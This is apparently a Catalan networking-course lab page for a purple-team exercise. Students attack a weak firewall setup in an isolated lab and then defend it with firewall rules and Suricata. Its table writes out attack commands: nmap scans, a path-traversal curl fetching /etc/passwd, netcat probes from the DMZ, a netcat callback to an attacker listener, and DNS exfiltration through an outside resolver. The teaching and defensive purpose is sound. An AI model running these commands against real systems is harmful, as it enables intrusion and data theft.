# Lab 4 · Porpra

!!! abstract "Objectiu"
    Un equip ataca i l'altre defensa, i després **es canvien**. Vuit atacs contra la configuració del [lab 2](lab2-heretat.md); els mateixos vuit quan ja està arreglada i amb Suricata al mig. Temps: 2 h.

!!! danger "Només al laboratori"
    Amb el compromís ètic signat, dins de la xarxa aïllada i contra màquines teves. Fer això contra una xarxa d'algú altre és un **delicte**, encara que sigui «només per provar».

## Demo

<div class="demo" data-demo="lab4-porpra"></div>

??? example "La demo en text"
    ```text
    --8<-- "docs/demos/lab4-porpra.txt"
    ```

## Part vermella

Carrega `heretat.xml` i prova els vuit **a mà** abans de passar el guió.

| # | Des de | Atac | Com |
| --- | --- | --- | --- |
| 1 | kali | Contrasenya de fàbrica per SSH | `ssh root@10.0.0.2` |
| 2 | kali | Escriptori remot publicat | `nmap -Pn -p 3389 10.0.0.2` |
| 3 | kali | Escaneig de la web | `nmap -p 80 --script http-enum 10.0.0.2` |
| 4 | kali | Demanar un fitxer del sistema | `curl 'http://10.0.0.2/?pagina=../../../../etc/passwd'` |
| 5 | web01 | Saltar de la DMZ a la LAN | `nc -zvw2 192.168.10.20 445` |
| 6 | web01 | Trucar a casa de l'atacant | A kali, `nc -lvnp 4444`; a web01, `nc 10.0.0.66 4444` |
| 7 | web01 | L'administració del tallafocs | `nc -zvw2 172.16.0.1 22` |
| 8 | pc01 | Treure dades per un DNS de fora | `dig @9.9.9.9 opnsense.org` |

Els atacs 5, 6 i 7 parteixen de la idea que **ja han entrat a la web**. Un dia passarà. La DMZ és per a aquell dia.

```bash
./ataca.sh kali      # a kali
./ataca.sh web01     # a web01
./ataca.sh pc01      # a pc01
```

??? example "`ataca.sh`"
    ```bash
    --8<-- "exemples/lab4-porpra/ataca.sh"
    ```

## Part blava

1. La solució del [lab 2](lab2-heretat.md) i les regles del [lab 1](lab1-zones.md).
2. Suricata a la WAN, **primer mirant**: [L8](../l08-suricata.md). Quins dels vuit veu?
3. Quan ho sàpigues, que aturi.

| # | Qui l'atura |
| --- | --- |
| 1, 2 | Les regles: a la WAN només hi ha la web |
| 3, 4 | **Suricata**: la web ha d'estar oberta, i només ell mira què es demana |
| 5, 6, 7 | Les regles de la DMZ |
| 8 | La regla de «només el nostre DNS» |

??? question "Fes l'atac 4 canviant «/etc/passwd» per «/etc/hostname». Què passa?"
    Passa. La regla busca `/etc/passwd`, i res més. Suricata atura el que coneix; qui ha d'impedir que la web llegeixi fitxers és **la web**.

??? question "I si la web fos HTTPS?"
    Suricata no veuria ni el 3 ni el 4. Caldria que un *proxy* invers o un WAF, que sí que té el certificat, mirés la petició.

## Part porpra: junts

Agafeu un atac que **no** s'hagi aturat (n'hi ha: el d'`/etc/hostname`, o un escaneig lent amb un altre *User-Agent*) i decidiu entre els dos equips si val la pena aturar-lo, on i què costaria.

## Entrega

1. Per a cada atac: abans, després, qui l'atura i **la línia del registre** que ho prova.
2. Una hora a hora de l'atac, feta només amb els registres del tallafocs. La part blava l'escriu sense preguntar res a la vermella.
3. Un **novè** atac, i què hi faríeu.
